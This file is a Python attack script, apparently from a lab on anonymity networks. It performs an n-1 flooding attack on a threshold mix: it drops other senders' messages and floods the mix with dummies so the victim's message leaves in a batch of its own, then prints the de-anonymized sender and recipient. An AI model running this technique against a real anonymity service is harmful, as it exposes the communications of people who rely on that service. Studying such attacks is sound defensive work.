import argparse
import json
import socket
import threading
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

lock = threading.Lock()
victim_seen = False
flooded = False
suppressed = 0
dummies = set()


def send_dummy(host, port, i):
    body = f"__dummy_{i:04d}__{uuid.uuid4().hex[:6]}__"
    dummies.add(body)
    payload = json.dumps({"type": "send", "from": f"_d{i}", "to": f"_d{i}", "body": body}) + "\n"
    with socket.create_connection((host, port)) as s:
        s.sendall(payload.encode())
        s.recv(1024)
    print(f"[ATTACK] Dummy #{i} enviado: {body}")


class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        global victim_seen, flooded, suppressed
        data = json.loads(self.rfile.read(int(self.headers.get("Content-Length", 0))))

        if self.path == "/message":
            sender = data.get("from", "")
            with lock:
                if sender == self.server.args.victim and not victim_seen:
                    victim_seen = True
                    for i in range(self.server.args.threshold - 1):
                        send_dummy(self.server.args.mix_host, self.server.args.mix_port, i)
                    flooded = True
                    print("[ATTACK] Flood concluído.")
                    action = "forward"
                elif sender == self.server.args.victim or flooded:
                    action = "forward"
                else:
                    suppressed += 1
                    action = "drop"

            print(f"[ATTACK] {sender} -> {action.upper()}")
            resp = json.dumps({"action": action}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(resp)))
            self.end_headers()
            self.wfile.write(resp)

        elif self.path == "/batch":
            with lock:
                real = [m for m in data.get("messages", []) if m.get("body") not in dummies]
            print(f"\n=== ATTACK RESULT (Batch #{data.get('batch_number')}) ===")
            print(f"Victim: {self.server.args.victim} | Suppressed: {suppressed} | Dummies: {len(dummies)}")
            for m in real:
                print(f"  DE-ANONYMIZED -> from={m['from']} to={m['to']} body={m['body']}")
            print("=" * 48 + "\n")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", "2")
            self.end_headers()
            self.wfile.write(b"{}")

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--victim", required=True)
    p.add_argument("--threshold", type=int, default=5)
    p.add_argument("--mix-host", default="127.0.0.1")
    p.add_argument("--mix-port", type=int, default=9000)
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=8080)
    args = p.parse_args()

    srv = ThreadingHTTPServer((args.host, args.port), Handler)
    srv.args = args
    print(f"[ATTACK] Ativo em http://{args.host}:{args.port} | Vítima={args.victim}")
    srv.serve_forever()